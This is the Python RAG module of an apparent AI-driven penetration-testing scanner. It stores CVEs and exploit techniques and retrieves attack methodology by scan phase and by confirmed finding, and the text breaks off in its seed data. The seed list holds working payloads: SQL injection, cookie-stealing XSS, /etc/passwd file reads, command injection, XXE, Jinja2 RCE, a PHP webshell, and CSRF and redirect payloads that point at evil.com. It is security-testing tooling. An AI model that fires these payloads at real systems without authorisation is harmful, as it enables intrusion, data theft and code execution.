"""
RAG (Retrieval-Augmented Generation) System for AgenticScanner.
Uses ChromaDB for vector storage + Ollama nomic-embed-text for embeddings.
Stores CVE data, exploit techniques, scan results for intelligent retrieval.
"""
import json
import logging
import os
import re
import hashlib
from datetime import datetime
from pathlib import Path
from typing import Optional

# On TLS-intercepted / offline networks, sentence-transformers + huggingface_hub otherwise BLOCK
# scan startup for minutes, retrying HEAD requests to huggingface.co with exponential backoff
# (observed: 'SSL: CERTIFICATE_VERIFY_FAILED self-signed certificate in chain' + connection resets).
# Default to offline (cache-only) so the embedder loads instantly from the local cache or fails
# fast — RAG then degrades gracefully instead of hanging every scan. Opt back in with SCANNER_HF_ONLINE=1.
if os.getenv("SCANNER_HF_ONLINE", "").lower() not in ("1", "true", "yes"):
    os.environ.setdefault("HF_HUB_OFFLINE", "1")
    os.environ.setdefault("TRANSFORMERS_OFFLINE", "1")

logger = logging.getLogger(__name__)

# #17: quiet chromadb/posthog telemetry (set before chromadb is imported in initialize())
# so it does not emit an "ignored atexit" traceback on shutdown. Covers non-CLI import paths.
os.environ.setdefault("ANONYMIZED_TELEMETRY", "False")
os.environ.setdefault("CHROMA_TELEMETRY_IMPL", "none")


class RAGSystem:
    """RAG system with ChromaDB vector store and Ollama embeddings."""

    def __init__(
        self,
        persist_dir: Optional[str] = None,
        embedding_model: str = "nomic-embed-text",
        ollama_base_url: str = "http://localhost:11434",
    ):
        # Canonical, cwd-INDEPENDENT location. Anchored at the repo root (this rag.py is an
        # editable install pointing at the main source tree), overridable via RAG_DB_PATH.
        # Was "./rag_db" (relative to cwd) — which silently gave a DIFFERENT knowledge base
        # depending on whether a scan launched from the main checkout or a git worktree.
        if not persist_dir:
            persist_dir = os.getenv("RAG_DB_PATH") or str(Path(__file__).resolve().parents[2] / "rag_db")
        self.persist_dir = Path(persist_dir)
        self.persist_dir.mkdir(parents=True, exist_ok=True)
        self.embedding_model = embedding_model
        self.ollama_base_url = ollama_base_url
        self._client = None
        self._collections = {}
        self._embed_fn = None
        self._initialized = False

    def initialize(self):
        """Initialize ChromaDB and embedding function."""
        if self._initialized:
            return
        try:
            import chromadb
            from chromadb.config import Settings
            
            try:
                self._client = chromadb.PersistentClient(
                    path=str(self.persist_dir),
                    settings=Settings(anonymized_telemetry=False),
                )
            except BaseException as db_err:
                # ChromaDB Rust bindings can panic with a corrupted/locked SQLite DB
                # (pyo3_runtime.PanicException inherits from BaseException). A transient open
                # failure (partial write, an interrupted rag-fetch, a git/worktree op touching
                # the store) must NEVER nuke the whole knowledge base — that silently wiped the
                # entire ingested corpus. MOVE it aside (recoverable) instead of deleting, and
                # log loudly so a re-ingest is obvious.
                backup = self.persist_dir.with_name(
                    self.persist_dir.name + ".corrupt-" + datetime.now().strftime("%Y%m%d_%H%M%S"))
                logger.error(f"[RAG] Could NOT open the knowledge base ({db_err}). Moving it aside to "
                             f"'{backup}' and starting EMPTY — re-ingest your corpus (rag-fetch / rag-ingest). "
                             f"Nothing was deleted; the old store is recoverable at that path.")
                try:
                    if self.persist_dir.exists():
                        self.persist_dir.rename(backup)
                except Exception as mv_err:
                    # Leave the existing data intact rather than deleting it; let RAG degrade to
                    # unavailable (the outer handler sets _initialized=False) — data safety wins.
                    logger.error(f"[RAG] Could not move the corrupt store aside ({mv_err}); leaving it "
                                 f"in place and disabling RAG so no data is lost.")
                    raise
                self.persist_dir.mkdir(parents=True, exist_ok=True)
                self._client = chromadb.PersistentClient(
                    path=str(self.persist_dir),
                    settings=Settings(anonymized_telemetry=False),
                )
            
            # #16: pick the embedder. On a GPU-constrained box the Ollama embedder competes
            # CONSISTENCY IS CRITICAL: query embeddings MUST use the same model as the stored doc
            # embeddings, or retrieval returns cross-vector-space GARBAGE (observed: distance ~450
            # and wrong docs when docs were mpnet but a query fell back to Ollama). So the DEFAULT
            # is now the deterministic CPU sentence-transformers embedder (all-mpnet-base-v2): it is
            # always installed, never depends on whether a given code path loaded .env, and doesn't
            # fight the worker LLM for the 4GB GPU. Ollama is used ONLY when explicitly requested
            # (RAG_EMBEDDER=ollama) and reachable.
            import os
            prefer = os.getenv("RAG_EMBEDDER", "").lower().strip()
            if prefer == "ollama":
                self._embed_fn = OllamaEmbeddingFunction(
                    model=self.embedding_model, base_url=self.ollama_base_url)
            else:
                st = SentenceTransformerEmbeddingFunction()
                if st.is_available():
                    self._embed_fn = st
                    logger.info("[RAG] Using sentence-transformers (all-mpnet-base-v2, CPU) — "
                                "deterministic embedder consistent across ingest + query")
                else:
                    logger.warning("[RAG] sentence-transformers unavailable — falling back to Ollama "
                                   "embeddings; ensure the SAME embedder is used for ingest AND query")
                    self._embed_fn = OllamaEmbeddingFunction(
                        model=self.embedding_model, base_url=self.ollama_base_url)

            # Probe with a REALISTIC-length doc (not "test") so a setup that will time out on
            # real documents falls back to the CPU embedder NOW instead of failing every call
            # during the scan (that was the "[RAG] Embedding error: timed out" spam).
            try:
                probe = ("SQL injection is a web vulnerability where untrusted input reaches a "
                         "database query, enabling data exfiltration or auth bypass. ") * 4
                test_result = self._embed_fn([probe])
                if not test_result or all(v == 0.0 for v in test_result[0]):
                    raise ConnectionError("embedder returned zero vectors")
            except Exception:
                logger.info("[RAG] Primary embedder unavailable/slow — trying sentence-transformers (CPU) fallback...")
                fallback = SentenceTransformerEmbeddingFunction()
                if fallback.is_available():
                    self._embed_fn = fallback
                    logger.info("[RAG] Using sentence-transformers (all-MiniLM-L6-v2, CPU) for embeddings")
                else:
                    logger.warning("[RAG] No embedding provider available — using zero-vector fallback "
                                   "(install sentence-transformers, or set RAG_EMBEDDER=cpu, for working RAG)")
            
            # Initialize collections
            self._collections["cve"] = self._client.get_or_create_collection(
                name="cve_knowledge",
                embedding_function=self._embed_fn,
                metadata={"description": "CVE and vulnerability knowledge base"},
            )
            self._collections["exploits"] = self._client.get_or_create_collection(
                name="exploit_techniques",
                embedding_function=self._embed_fn,
                metadata={"description": "Exploit techniques and payloads"},
            )
            self._collections["scan_results"] = self._client.get_or_create_collection(
                name="scan_results",
                embedding_function=self._embed_fn,
                metadata={"description": "Past scan results and findings"},
            )
            self._collections["tools"] = self._client.get_or_create_collection(
                name="tool_knowledge",
                embedding_function=self._embed_fn,
                metadata={"description": "Tool usage patterns and tips"},
            )
            self._collections["methodology"] = self._client.get_or_create_collection(
                name="methodology",
                embedding_function=self._embed_fn,
                metadata={"description": "Ingested pentest methodology / writeups / advisories"},
            )
            
            self._initialized = True
            logger.info(f"[RAG] Initialized with {len(self._collections)} collections at {self.persist_dir}")
            
        except ImportError:
            logger.warning("[RAG] chromadb not installed. Run: pip install chromadb")
        except BaseException as e:
            logger.error(f"[RAG] Init error: {e}")

    def add_cve_knowledge(self, cve_id: str, description: str, affected: str, 
                          severity: str, exploit_available: bool = False,
                          references: list[str] = None):
        """Add CVE knowledge to the database."""
        if not self._initialized:
            self.initialize()
        if not self._initialized:
            return
        
        doc_id = f"cve_{cve_id}"
        text = f"CVE: {cve_id}\nSeverity: {severity}\nAffected: {affected}\n{description}"
        if exploit_available:
            text += "\nExploit: Available"
        
        self._collections["cve"].upsert(
            ids=[doc_id],
            documents=[text],
            metadatas=[{
                "cve_id": cve_id,
                "severity": severity,
                "affected": affected,
                "exploit_available": str(exploit_available),
                "added": datetime.now().isoformat(),
            }],
        )

    def add_exploit_technique(self, category: str, technique: str, 
                              payload: str = "", tool: str = "",
                              success_rate: float = 0.0):
        """Add exploit technique to the database."""
        if not self._initialized:
            self.initialize()
        if not self._initialized:
            return
        
        doc_id = f"exploit_{hashlib.md5(f'{category}_{technique}'.encode()).hexdigest()[:12]}"
        text = f"Category: {category}\nTechnique: {technique}"
        if payload:
            text += f"\nPayload: {payload}"
        if tool:
            text += f"\nTool: {tool}"
        
        self._collections["exploits"].upsert(
            ids=[doc_id],
            documents=[text],
            metadatas=[{
                "category": category,
                "tool": tool,
                "success_rate": str(success_rate),
                "added": datetime.now().isoformat(),
            }],
        )

    def add_scan_result(self, target: str, finding: dict, context: str = ""):
        """Add a scan finding to the database for future reference."""
        if not self._initialized:
            self.initialize()
        if not self._initialized:
            return
        
        _title = finding.get("title", "")
        _raw_id = f"{target}_{_title}_{datetime.now().isoformat()}"
        doc_id = f"scan_{hashlib.md5(_raw_id.encode()).hexdigest()[:12]}"
        text = (
            f"Target: {target}\n"
            f"Finding: [{finding.get('severity', 'info')}] {finding.get('title', '')}\n"
            f"Category: {finding.get('category', '')}\n"
            f"Description: {finding.get('description', '')}\n"
        )
        if context:
            text += f"Context: {context}\n"
        
        self._collections["scan_results"].upsert(
            ids=[doc_id],
            documents=[text],
            metadatas=[{
                "target": target,
                "severity": finding.get("severity", "info"),
                "category": finding.get("category", ""),
                "added": datetime.now().isoformat(),
            }],
        )

    def add_tool_knowledge(self, tool_name: str, usage_pattern: str, 
                           tips: str = "", common_errors: str = ""):
        """Add tool usage knowledge."""
        if not self._initialized:
            self.initialize()
        if not self._initialized:
            return
        
        doc_id = f"tool_{tool_name}_{hashlib.md5(usage_pattern.encode()).hexdigest()[:8]}"
        text = f"Tool: {tool_name}\nUsage: {usage_pattern}"
        if tips:
            text += f"\nTips: {tips}"
        if common_errors:
            text += f"\nCommon Errors: {common_errors}"
        
        self._collections["tools"].upsert(
            ids=[doc_id],
            documents=[text],
            metadatas=[{
                "tool": tool_name,
                "added": datetime.now().isoformat(),
            }],
        )

    # ── external knowledge ingestion (grow the KB beyond the hardcoded seed) ─────────────────
    @staticmethod
    def _chunk_text(text: str, size: int = 900, overlap: int = 120) -> list[str]:
        text = re.sub(r"\s+", " ", text or "").strip()
        out, i = [], 0
        while i < len(text):
            out.append(text[i:i + size])
            i += max(1, size - overlap)
        return [c for c in out if len(c) > 40]

    @staticmethod
    def _html_to_text(raw: str) -> str:
        import html as _h
        raw = re.sub(r"(?is)<(script|style)[^>]*>.*?</\1>", " ", raw or "")
        raw = re.sub(r"(?s)<[^>]+>", " ", raw)
        return _h.unescape(raw)

    def ingest_document(self, text: str, source: str = "manual", title: str = "",
                        collection: str = "methodology", metadata: dict = None,
                        skip_existing: bool = True) -> int:
        """Chunk + embed arbitrary knowledge (pentest methodology, PortSwigger/OSCP notes, advisories,
        exploit writeups) into RAG so the agent retrieves it during scans. Returns #chunks stored.
        This is the path to GROW the knowledge base beyond the small hardcoded seed.
        With skip_existing (default), a source already ingested is NOT re-embedded — so re-running a
        bulk ingest is resumable and cheap (only new files are embedded); ids are content-derived so
        nothing ever duplicates."""
        if not self._initialized:
            self.initialize()
        if not self._initialized:
            return 0
        coll = self._collections.get(collection)
        if coll is None:
            coll = self._client.get_or_create_collection(
                name=collection, embedding_function=self._embed_fn,
                metadata={"description": "ingested knowledge"})
            self._collections[collection] = coll
        base = hashlib.md5((source + "|" + title).encode("utf-8", "replace")).hexdigest()[:10]
        # resume: if this exact source was already ingested, skip the (slow) re-embedding entirely.
        if skip_existing:
            try:
                got = coll.get(ids=[f"doc_{base}_0"])
                if got and got.get("ids"):
                    return 0
            except Exception:
                pass
        chunks = self._chunk_text(text)
        if not chunks:
            return 0
        ids = [f"doc_{base}_{i}" for i in range(len(chunks))]
        metas = [{"source": source[:200], "title": title[:120], "chunk": i, **(metadata or {})}
                 for i in range(len(chunks))]
        # upsert in modest batches so a huge document doesn't blow the embedder call
        for s in range(0, len(chunks), 64):
            coll.upsert(ids=ids[s:s + 64], documents=chunks[s:s + 64], metadatas=metas[s:s + 64])
        logger.info(f"[RAG] ingested {len(chunks)} chunks from {source[:80]} into '{collection}'")
        return len(chunks)

    def ingest_path(self, path: str, collection: str = "methodology") -> int:
        """Ingest a file, or every .md/.txt/.html/.json under a directory, into RAG."""
        p = Path(path)
        if p.is_dir():
            total = 0
            for f in sorted(p.rglob("*")):
                if f.is_file() and f.suffix.lower() in (".md", ".txt", ".html", ".htm", ".json", ".rst"):
                    total += self.ingest_path(str(f), collection)
            return total
        try:
            raw = p.read_text(encoding="utf-8", errors="replace")
        except Exception as e:
            logger.warning(f"[RAG] cannot read {path}: {e}")
            return 0
        if p.suffix.lower() in (".html", ".htm"):
            raw = self._html_to_text(raw)
        return self.ingest_document(raw, source=str(p), title=p.stem, collection=collection)

    def ingest_url(self, url: str, collection: str = "methodology") -> int:
        """Fetch a URL, strip HTML, and ingest its text into RAG."""
        try:
            import httpx
            r = httpx.get(url, timeout=25, follow_redirects=True,
                          headers={"User-Agent": "Mozilla/5.0 (AgenticScanner RAG ingest)"})
            raw = r.text
        except Exception as e:
            logger.warning(f"[RAG] ingest_url failed for {url}: {e}")
            return 0
        return self.ingest_document(self._html_to_text(raw), source=url, title=url, collection=collection)

    def query(self, question: str, collection: str = "cve", n_results: int = 5) -> list[dict]:
        """Query a collection for relevant knowledge.
        
        Args:
            question: Natural language query
            collection: Which collection to search (cve, exploits, scan_results, tools)
            n_results: Number of results to return
        
        Returns:
            List of relevant documents with metadata
        """
        if not self._initialized:
            self.initialize()
        if not self._initialized:
            return []
        
        if collection not in self._collections:
            return []

        # Querying an EMPTY collection throws a chroma "hnsw segment reader: Nothing found on disk"
        # error — skip it quietly (common early in a scan before cve/exploits/tools are seeded).
        try:
            if self._collections[collection].count() == 0:
                return []
        except Exception:
            pass

        try:
            results = self._collections[collection].query(
                query_texts=[question],
                n_results=n_results,
            )
            
            docs = []
            if results and results["documents"]:
                for i, doc in enumerate(results["documents"][0]):
                    entry = {
                        "text": doc,
                        "metadata": results["metadatas"][0][i] if results["metadatas"] else {},
                        "distance": results["distances"][0][i] if results["distances"] else 0,
                    }
                    docs.append(entry)
            return docs
        except Exception as e:
            logger.error(f"[RAG] Query error: {e}")
            return []

    def query_all(self, question: str, n_results: int = 3) -> dict[str, list[dict]]:
        """Query all collections for relevant knowledge."""
        results = {}
        for name in self._collections:
            docs = self.query(question, collection=name, n_results=n_results)
            if docs:
                results[name] = docs
        return results

    # vuln category (often a terse acronym) -> a descriptive query that embeds well against the corpus
    _CAT_QUERY = {
        "sqli": "SQL injection exploitation dump database union blind",
        "xss": "cross-site scripting XSS payload context breakout exploitation",
        "ssrf": "server-side request forgery SSRF cloud metadata internal exploitation",
        "xxe": "XML external entity XXE injection file read out-of-band exploitation",
        "ssti": "server-side template injection SSTI Jinja FreeMarker RCE exploitation",
        "rce": "remote code execution reverse shell command injection exploitation",
        "command_injection": "OS command injection reverse shell separators exploitation",
        "lfi": "local file inclusion path traversal log poisoning php filter exploitation",
        "path_traversal": "directory path traversal file read exploitation",
        "idor": "insecure direct object reference broken access control exploitation",
        "auth": "authentication bypass password reset session exploitation",
        "jwt": "JWT attack alg none weak HMAC secret jku kid forgery",
        "deserialization": "insecure deserialization gadget chain ysoserial phpggc ViewState RCE",
        "host_header_injection": "host header injection password reset web cache poisoning",
        "web_cache_poisoning": "web cache poisoning unkeyed header reflection exploitation",
        "http_parameter_pollution": "HTTP parameter pollution filter bypass",
        "xml_injection": "XML injection markup exploitation",
        "crlf": "CRLF HTTP response header injection exploitation",
        "open_redirect": "open redirect bypass exploitation",
        "ldap_injection": "LDAP injection filter exploitation",
        "xpath_injection": "XPath injection exploitation",
        "ssi": "server-side includes SSI injection exploitation",
        "mail_header_injection": "email SMTP header injection exploitation",
        "vulnerable_library": "vulnerable JavaScript library known CVE exploitation",
    }

    # phase -> a methodology query that matches what the agent should be doing in that phase
    _PHASE_QUERY = {
        "recon": "reconnaissance enumeration methodology open ports services",
        "discovery": "content discovery hidden endpoints attack surface enumeration",
        "exploitation": "exploitation technique payload proof of impact",
        "post_exploit": "privilege escalation post exploitation pivoting active directory lateral movement",
        "post-exploit": "privilege escalation post exploitation pivoting active directory lateral movement",
        "reporting": "",
    }

    def retrieve(self, *, phase: str = "", findings=None, technologies=None, action: str = "",
                 last_error: str = "", target: str = "", extra: str = "",
                 budget_chars: int = 1600) -> str:
        """The unified, MULTI-SCENARIO retrieval used during a scan. It assembles prioritized queries
        from every signal available — the confirmed findings (what to exploit next), the current
        phase (recon/exploit/post-exploit methodology), the detected tech stack (CVEs + techniques),
        the tool being used (tips / output interpretation), an error/WAF condition (bypass/evasion),
        past scans, plus any free-text `extra` — runs them across all collections, de-duplicates,
        ranks by relevance (embedding distance) boosted by scenario priority, and returns a block
        capped at `budget_chars` so it NEVER floods the prompt regardless of corpus size."""
        if not self._initialized:
            self.initialize()
        if not self._initialized:
            return ""
        findings = findings or []
        technologies = technologies or []
        plans = []  # (query, collection, priority_weight)

        # 1) finding-driven (highest value): each distinct confirmed vuln class -> how to exploit it
        seen_cat = set()
        for f in list(findings)[-8:]:
            cat = (getattr(f, "category", None) or (f.get("category", "") if isinstance(f, dict) else "")).lower()
            if cat and cat not in seen_cat:
                seen_cat.add(cat)
                q = self._CAT_QUERY.get(cat, f"{cat} exploitation technique bypass")
                plans.append((q, "methodology", 3.0))
                plans.append((q, "exploits", 2.5))
        # 2) phase-driven methodology
        pq = self._PHASE_QUERY.get((phase or "").lower(), "")
        if pq:
            plans.append((pq, "methodology", 2.0))
        # 3) tech-stack-driven CVEs + techniques
        for t in technologies[:5]:
            plans.append((f"vulnerability exploit {t}", "cve", 2.0))
            plans.append((f"attack technique {t}", "methodology", 1.0))
        # 4) tool/action-driven: how to use it / interpret its output
        if action:
            plans.append((f"{action} usage tips flags output interpretation", "tools", 1.5))
            plans.append((f"{action} technique", "methodology", 1.0))
        # 5) error / WAF / stuck-driven: bypass + evasion knowledge
        le = (last_error or "").lower()
        if any(k in le for k in ("waf", "block", "403", "forbidden", "filter", "denied", "captcha", "rate limit")):
            plans.append(("WAF filter bypass evasion encoding obfuscation payload", "methodology", 2.5))
        # 6) free-text extra (caller-supplied focus)
        if extra:
            plans.append((extra, "methodology", 2.0))
            plans.append((extra, "exploits", 1.5))
        # 7) past scans for this target
        if target:
            plans.append((f"scan findings {target}", "scan_results", 1.0))

        hits, seen_txt = [], set()
        for q, coll, w in plans:
            for r in self.query(q, collection=coll, n_results=3):
                if r["distance"] > 1.5:
                    continue
                key = r["text"][:90]
                if key in seen_txt:
                    continue
                seen_txt.add(key)
                # relevance = distance minus a priority boost (lower is better)
                hits.append((r["distance"] - 0.18 * w, coll, r["text"]))
        hits.sort(key=lambda x: x[0])

        out, used = [], 0
        for _score, coll, txt in hits:
            snip = " ".join((txt or "").split())[:280]
            if used + len(snip) > budget_chars:
                break
            out.append(f"  [{coll}] {snip}")
            used += len(snip)
        return ("RAG KNOWLEDGE (retrieved for this scan context):\n" + "\n".join(out)) if out else ""

    def retrieve_for(self, topic: str, n: int = 4, budget_chars: int = 1000,
                     collections=("methodology", "exploits")) -> str:
        """Targeted single-topic retrieval (for the exploit-writer, the supervisor, a specific
        question). Returns the most relevant snippets across the given collections, deduped + capped."""
        if not self._initialized:
            self.initialize()
        if not self._initialized or not topic:
            return ""
        # expand a leading vuln-category acronym (e.g. "ssti ...") so it embeds against the corpus
        first = topic.split()[0].lower() if topic.split() else ""
        if first in self._CAT_QUERY:
            topic = self._CAT_QUERY[first] + " " + topic
        hits, seen = [], set()
        for coll in collections:
            for r in self.query(topic, collection=coll, n_results=n):
                if r["distance"] > 1.6:
                    continue
                k = r["text"][:90]
                if k in seen:
                    continue
                seen.add(k)
                hits.append((r["distance"], r["text"]))
        hits.sort(key=lambda x: x[0])
        out, used = [], 0
        for _d, txt in hits:
            s = " ".join((txt or "").split())[:320]
            if used + len(s) > budget_chars:
                break
            out.append(f"- {s}")
            used += len(s)
        return "\n".join(out)

    def get_context_for_target(self, target: str, technologies: list[str]) -> str:
        """Backward-compatible wrapper — delegates to the unified multi-scenario retrieve()."""
        return self.retrieve(technologies=technologies, target=target)

    def learn_from_scan(self, target: str, findings: list[dict], 
                        technologies: list[str], successful_tools: list[str]):
        """Auto-learn from completed scan results (P10)."""
        if not self._initialized:
            self.initialize()
        if not self._initialized:
            return
        
        # Store each finding
        for finding in findings:
            self.add_scan_result(target, finding)
        
        # Store successful tool patterns
        for tool in successful_tools:
            self.add_tool_knowledge(
                tool_name=tool,
                usage_pattern=f"Successfully used on {target} with tech stack: {', '.join(technologies[:3])}",
                tips=f"Found {len(findings)} vulnerabilities",
            )
        
        # Map techs to vulns for future reference
        for tech in technologies:
            for finding in findings:
                self.add_exploit_technique(
                    category=finding.get("category", "unknown"),
                    technique=f"{tech} → {finding.get('title', '')}",
                    tool=finding.get("tool_used", ""),
                    success_rate=1.0,
                )
        
        logger.info(f"[RAG] Learned from scan: {len(findings)} findings, "
                    f"{len(technologies)} techs, {len(successful_tools)} tools")

    @property
    def stats(self) -> dict:
        """Return RAG system statistics."""
        if not self._initialized:
            return {"status": "not initialized"}
        stats = {"status": "active", "persist_dir": str(self.persist_dir)}
        for name, col in self._collections.items():
            stats[f"{name}_count"] = col.count()
        return stats

    def seed_knowledge_base(self):
        """Seed with common vulnerability knowledge (P7)."""
        if not self._initialized:
            self.initialize()
        if not self._initialized:
            return

        # Common web vulnerability techniques
        techniques = [
            {
                "category": "sqli",
                "technique": "Union-based SQL Injection",
                "payload": "' UNION SELECT NULL,NULL,version()--",
                "tool": "sqlmap_url",
            },
            {
                "category": "sqli",
                "technique": "Time-based Blind SQL Injection",
                "payload": "' AND SLEEP(5)--",
                "tool": "sqlmap_url",
            },
            {
                "category": "sqli",
                "technique": "Error-based SQL Injection",
                "payload": "' AND extractvalue(1,concat(0x7e,version()))--",
                "tool": "sqlmap_url",
            },
            {
                "category": "xss",
                "technique": "Reflected XSS basic",
                "payload": "<script>alert(document.cookie)</script>",
                "tool": "xss_test",
            },
            {
                "category": "xss",
                "technique": "XSS with event handler",
                "payload": "\" onmouseover=\"alert(1)\" x=\"",
                "tool": "xss_test",
            },
            {
                "category": "xss",
                "technique": "XSS SVG payload",
                "payload": "<svg/onload=alert(1)>",
                "tool": "xss_test",
            },
            {
                "category": "xss",
                "technique": "XSS img onerror",
                "payload": "<img src=x onerror=alert(1)>",
                "tool": "xss_test",
            },
            {
                "category": "lfi",
                "technique": "Linux LFI /etc/passwd",
                "payload": "../../../../etc/passwd",
                "tool": "lfi_test",
            },
            {
                "category": "lfi",
                "technique": "LFI null byte bypass",
                "payload": "../../../../etc/passwd%00",
                "tool": "lfi_test",
            },
            {
                "category": "lfi",
                "technique": "LFI double encoding",
                "payload": "..%252f..%252f..%252f..%252fetc/passwd",
                "tool": "lfi_test",
            },
            {
                "category": "ssrf",
                "technique": "SSRF to localhost",
                "payload": "http://127.0.0.1:80/admin",
                "tool": "curl_get",
            },
            {
                "category": "rce",
                "technique": "Command injection semicolon",
                "payload": "; id",
                "tool": "ssh_command",
            },
            {
                "category": "rce",
                "technique": "Command injection pipe",
                "payload": "| cat /etc/passwd",
                "tool": "ssh_command",
            },
            {
                "category": "xxe",
                "technique": "XXE basic file read",
                "payload": '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
                "tool": "curl_post",
            },
            {
                "category": "ssti",
                "technique": "SSTI Jinja2 detection",
                "payload": "{{7*7}}",
                "tool": "curl_get",
            },
            {
                "category": "ssti",
                "technique": "SSTI Jinja2 RCE",
                "payload": "{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}",
                "tool": "curl_get",
            },
        ]

        for t in techniques:
            self.add_exploit_technique(**t)

        # ═══ NEW VULNERABILITY TECHNIQUES (v4) ═══
        v4_techniques = [
            # CSRF
            {"category": "csrf", "technique": "CSRF form auto-submit", "payload": '<form action="TARGET/change-email" method="POST"><input name="email" value="attacker@evil.com"><script>document.forms[0].submit()</script></form>', "tool": "csrf_test"},
            {"category": "csrf", "technique": "CSRF JSON body with fetch", "payload": 'fetch("TARGET/api/update",{method:"POST",credentials:"include",headers:{"Content-Type":"application/json"},body:\'{"email":"evil@x.com"}\'})', "tool": "csrf_test"},
            # CORS
            {"category": "cors", "technique": "CORS wildcard check", "payload": "curl -H 'Origin: https://evil.com' -I TARGET", "tool": "cors_test"},
            {"category": "cors", "technique": "CORS null origin bypass", "payload": "curl -H 'Origin: null' -I TARGET", "tool": "cors_test"},
            # JWT
            {"category": "jwt", "technique": "JWT none algorithm bypass", "payload": "Change alg to 'none', remove signature", "tool": "jwt_test"},
            {"category": "jwt", "technique": "JWT HMAC key confusion (RS256->HS256)", "payload": "Change RS256 to HS256, sign with public key", "tool": "jwt_test"},
            {"category": "jwt", "technique": "JWT weak secret brute-force", "payload": "hashcat -m 16500 jwt.txt -a 3 -w 2 rockyou.txt", "tool": "jwt_test"},
            # IDOR
            {"category": "idor", "technique": "IDOR sequential ID enumeration", "payload": "Loop over /api/users/1 through /api/users/100", "tool": "idor_test"},
            {"category": "idor", "technique": "IDOR via UUID prediction", "payload": "Check if UUIDs are v1 (time-based) and predictable", "tool": "idor_test"},
            # Open Redirect
            {"category": "open_redirect", "technique": "Open redirect URL bypass", "payload": "?url=//evil.com or ?url=https://target.com@evil.com", "tool": "open_redirect_test"},
            {"category": "open_redirect", "technique": "Open redirect with data URI", "payload": "?url=data:text/html,<script>alert(1)</script>", "tool": "open_redirect_test"},
            # CRLF
            {"category": "crlf", "technique": "CRLF header injection", "payload": "%0d%0aSet-Cookie:%20evil=value", "tool": "crlf_test"},
            {"category": "crlf", "technique": "CRLF response splitting", "payload": "%0d%0a%0d%0a<script>alert(1)</script>", "tool": "crlf_test"},
            # Host Header
            {"category": "host_header", "technique": "Host header injection for password reset poisoning", "payload": "Host: evil.com\r\nX-Forwarded-Host: evil.com", "tool": "host_header_test"},
            # HTTP Request Smuggling
            {"category": "smuggling", "technique": "CL.TE request smuggling", "payload": "Content-Length: 6\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nG", "tool": "smuggling_test"},
            {"category": "smuggling", "technique": "TE.CL request smuggling", "payload": "Transfer-Encoding: chunked\r\nContent-Length: 3\r\n\r\n1\r\nZ\r\n0\r\n", "tool": "smuggling_test"},
            # GraphQL
            {"category": "graphql", "technique": "GraphQL introspection query", "payload": '{"query":"{__schema{types{name fields{name type{name}}}}}"}', "tool": "graphql_test"},
            {"category": "graphql", "technique": "GraphQL batch query abuse", "payload": '[{"query":"{viewer{name}}"},{"query":"{viewer{email}}"}]', "tool": "graphql_test"},
            # File Upload
            {"category": "file_upload", "technique": "File upload PHP webshell", "payload": "<?php system($_GET['cmd']); ?> as image.php.jpg", "tool": "file_upload_test"},
            {"category": "file_upload", "technique": "File upload SVG XSS", "payload": '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>', "tool": "file_upload_test"},
            # Deserialization
            {"category": "deserialization", "technique": "Java deserialization ysoserial", "payload": "ysoserial CommonsCollections1 'id' | base64", "tool": "deserialization_test"},
            {"category": "deserialization", "technique": "PHP deserialization via unserialize", "payload": 'O:4:"User":1:{s:4:"role";s:5:"admin";}', "tool": "deserialization_test"},
            # WebSocket
            {"category": "websocket", "technique": "WebSocket CSWSH (Cross-Site WebSocket Hijacking)", "payload": "new WebSocket('wss://target.com/ws') from evil origin", "tool": "websocket_test"},
            # Race Condition
            {"category": "race_condition", "technique": "Race condition TOCTOU exploit", "payload": "Send 50 concurrent requests to /api/transfer", "tool": "race_condition_test"},
            # Cache Poisoning
            {"category": "cache_poison", "technique": "Web cache poisoning via X-Forwarded-Host", "payload": "X-Forwarded-Host: evil.com with cacheable response", "tool": "cache_poison_test"},
            # SSL/TLS
            {"category": "ssl", "technique": "SSL weak cipher detection", "payload": "nmap --script ssl-enum-ciphers -p 443 TARGET", "tool": "ssl_test"},
            {"category": "ssl", "technique": "SSL certificate validation", "payload": "openssl s_client -connect TARGET:443 -servername TARGET", "tool": "ssl_test"},
            # Cloud Misconfig
            {"category": "cloud_misconfig", "technique": "AWS S3 bucket enumeration", "payload": "aws s3 ls s3://TARGET-bucket --no-sign-request", "tool": "cloud_enum"},
            {"category": "cloud_misconfig", "technique": "Azure blob storage enumeration", "payload": "curl https://TARGET.blob.core.windows.net/TARGET?restype=container&comp=list", "tool": "cloud_enum"},
        ]

        for t in v4_techniques:
            self.add_exploit_technique(**t)

        # Common CVEs for popular software
        cves = [
            {"cve_id": "CVE-2021-44228", "description": "Log4Shell - Apache Log4j RCE via JNDI injection", "affected": "Apache Log4j 2.x < 2.15.0", "severity": "critical", "exploit_available": True},
            {"cve_id": "CVE-2023-44487", "description": "HTTP/2 Rapid Reset DDoS vulnerability", "affected": "HTTP/2 implementations", "severity": "high", "exploit_available": True},
            {"cve_id": "CVE-2024-3400", "description": "Palo Alto PAN-OS command injection in GlobalProtect", "affected": "PAN-OS 10.2, 11.0, 11.1", "severity": "critical", "exploit_available": True},
            {"cve_id": "CVE-2023-23397", "description": "Microsoft Outlook privilege elevation via NTLM relay", "affected": "Microsoft Outlook", "severity": "critical", "exploit_available": True},
            {"cve_id": "CVE-2021-26855", "description": "ProxyLogon - Microsoft Exchange SSRF to RCE", "affected": "Exchange Server 2013-2019", "severity": "critical", "exploit_available": True},
            {"cve_id": "CVE-2023-34362", "description": "MOVEit Transfer SQL injection to RCE", "affected": "MOVEit Transfer < 2023.0.1", "severity": "critical", "exploit_available": True},
            {"cve_id": "CVE-2022-22965", "description": "Spring4Shell - Spring Framework RCE via data binding", "affected": "Spring Framework 5.3.0-5.3.17", "severity": "critical", "exploit_available": True},
            {"cve_id": "CVE-2021-21972", "description": "VMware vCenter RCE via file upload", "affected": "vCenter Server 6.5-7.0", "severity": "critical", "exploit_available": True},
            {"cve_id": "CVE-2023-22515", "description": "Atlassian Confluence privilege escalation", "affected": "Confluence Data Center 8.0.0-8.5.1", "severity": "critical", "exploit_available": True},
            {"cve_id": "CVE-2024-21762", "description": "Fortinet FortiOS out-of-bound write RCE", "affected": "FortiOS 7.4.0-7.4.2", "severity": "critical", "exploit_available": True},
        ]

        for c in cves:
            self.add_cve_knowledge(**c)

        # Tool usage knowledge
        tool_tips = [
